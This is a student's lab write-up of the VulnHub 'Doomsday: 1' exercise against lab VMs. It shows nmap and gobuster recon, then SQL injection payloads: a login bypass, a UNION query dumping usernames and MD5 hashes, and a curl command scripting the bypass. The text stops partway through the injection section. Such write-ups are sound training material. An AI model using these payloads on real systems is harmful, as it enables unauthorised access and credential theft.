# Lab8_Doomsday

**Name:** MUHAMMAD ASYIFF HAKIMI BIN JAMALI
**Group:** L01-B03

VulnHub boot2root writeup — **Doomsday: 1** by *c0rruptedb1t*. Two VMs on a VirtualBox Host-only network: the **Control Server** (`192.168.56.105`) and the firewalled **Doomsday Server** (`192.168.56.107`, reachable only *through* `.105`). Attacker is Kali (`192.168.56.50`).

> **Goal:** Disable the Stheno Corporation doomsday device and retrieve the flag from `http://192.168.56.105/flag.php`.

| Host | Role | Open ports |
|------|------|-----------|
| `192.168.56.105` | Control Server | 22 SSH · 80 HTTP · 110 POP3 · 30109 (custom "SthenoDev") |
| `192.168.56.107` | Doomsday Server (internal) | 21 FTP · 80 HTTP · 20507 (ICBM control interface) |

---

## 1. Reconnaissance (Nmap)

**Purpose:** find live hosts and open ports/services on the target.

```bash
sudo nmap -p- --min-rate 5000 -oN nmap-control-allports.txt 192.168.56.105
```
Four ports open: 22, 80, 110, and an unusual **30109**.

![nmap all ports](01-nmap-allports.png)

Service/version detection on those ports:
```bash
sudo nmap -sC -sV -p22,80,110,30109 -oN nmap-control-deep.txt 192.168.56.105
```
SSH = OpenSSH 7.9p1 Debian, HTTP = Apache 2.4.38, 110 = POP3, and 30109 banners as **"Verison Out Of Date"** (a custom service).

![nmap deep 1](02-nmap-deep-1.png)
![nmap deep 2](03-nmap-deep-2.png)

---

## 2. Web Enumeration

**Purpose:** explore the web app for entry points. The homepage shows a doomsday **countdown** (a decoy / timer).

![countdown homepage](04-countdown-home.png)

Viewing `resources/countdown.js` confirms it's just a front-end timer (no secret here).

![countdown.js](05-countdown-js.png)

Directory listing is enabled on `/resources/` (fonts, logos, `earth.jpg`).

![resources index](06-resources-index.png)

**Directory brute-force** to find hidden paths:
```bash
gobuster dir -u http://192.168.56.105 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html -o gobuster-80.txt
```
Found: `/login/`, `/resources/`, `/javascript/`, `/flag.php`, `/phpmyadmin/`.

![gobuster](07-gobuster.png)

`flag.php` is the win page — currently **not completed**:

![flag.php before](08-flagphp-before.png)

The real entry point is the **login portal** at `/login/`:

![login page](09-login-page.png)

---

## 3. SQL Injection

**Purpose:** bypass authentication and extract data from the database.

**Auth bypass** on the login form:
```
Username: ' OR '1'='1' -- -
Password: x
```
This logs in as **Administrator** and reveals a **"Query Email"** function.

![login bypass → admin panel](10-login-bypass-admin.png)

The "Query Email" (`qUser`) parameter is vulnerable to **UNION-based SQLi** (1 column). Dump the `users` table:
```
zzz' UNION SELECT group_concat(username,0x3a,password SEPARATOR 0x0a) FROM users-- -
```
Returns 8 users with MD5 password hashes.

![SQLi union dump](11-sqli-union-dump.png)

Repeat the injection from the terminal (keeping the session cookie) to script it:
```bash
curl -s -c cookies.txt "http://192.168.56.105/login/index.php" \
  --data-urlencode "username=' OR '1'='1' -- -" --data-urlencode "password=x" \
  --data "LoginUser=Submit" -o admin.html
```

